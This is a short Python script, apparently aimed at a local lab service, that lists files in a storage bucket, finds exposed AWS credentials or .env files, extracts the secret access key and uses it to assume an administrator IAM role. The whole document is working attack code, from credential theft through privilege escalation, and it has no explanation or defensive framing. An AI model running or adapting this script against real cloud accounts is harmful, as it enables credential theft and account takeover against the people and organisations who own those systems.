# cloud_enum.py - S3 Enumeration & IAM Hijacking Script
import requests
import re

S3_BUCKET_URL = "http://127.0.0.1:5064"
IAM_API_URL = "http://127.0.0.1:5064/api/iam/assume-role"

def exploit_cloud():
    print("[*] Initiating Cloud Bucket Enumeration...")
    
    # Phase 1: Enumerate the Bucket
    try:
        response = requests.get(S3_BUCKET_URL)
        files = response.json().get("Files", [])
        print(f"[+] Discovered {len(files)} files in public bucket.")
    except Exception as e:
        print("[-] Failed to connect to bucket.")
        return

    # Phase 2: Identify and Extract Sensitive Files
    target_file = None
    for file in files:
        if ".aws/credentials" in file or ".env" in file:
            target_file = file
            print(f"[!] CRITICAL: Found exposed credentials file -> {file}")
            break
            
    if not target_file:
        print("[-] No sensitive files found in bucket.")
        return

    # Phase 3: Download and Parse the Credentials
    print(f"[*] Downloading {target_file}...")
    file_resp = requests.get(f"{S3_BUCKET_URL}/{target_file}")
    file_content = file_resp.text
    
    # Regex to extract the AWS Secret Key
    secret_key_match = re.search(r'aws_secret_access_key=(.+)', file_content)
    if secret_key_match:
        stolen_key = secret_key_match.group(1).strip()
        print(f"[+] SUCCESS: Extracted AWS Secret Key: {stolen_key}")
    else:
        print("[-] Could not parse AWS keys from file.")
        return

    # Phase 4: Privilege Escalation (Assuming IAM Role)
    print("\n[*] Attempting to Assume Cloud Administrator IAM Role...")
    headers = {"Authorization": f"Bearer {stolen_key}"}
    
    hijack_resp = requests.post(IAM_API_URL, headers=headers)
    if hijack_resp.status_code == 200:
        print("[!!!] CLOUD COMPROMISED: Admin Role Assumed [!!!]")
        print("-" * 50)
        print(hijack_resp.text)
        print("-" * 50)
    else:
        print("[-] IAM Exploit failed. Access Denied.")

if __name__ == "__main__":
    exploit_cloud()